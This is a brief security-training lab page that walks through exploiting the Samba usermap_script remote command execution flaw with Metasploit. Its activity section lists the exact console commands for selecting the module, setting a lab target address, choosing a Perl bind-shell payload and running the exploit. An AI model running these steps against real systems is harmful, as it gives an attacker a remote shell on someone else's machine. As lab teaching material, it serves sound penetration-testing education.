# Samba usermap remote command execution

## Pre requisites
[Intro to Nmap and Metasploit](intro-nmap-metasploit)
## Intro

## Activity

Samba usermap_script
--------------------

    search samba
    use multi/samba/usermap_script
    set RHOST 192.168.99.100
    show payloads
    set payload cmd/unix/bind_perl
    exploit
ctrl z to make it a background session

## Extensions
[Meterpreter Shell Upgrade](meterpreter-shell-upgrade)
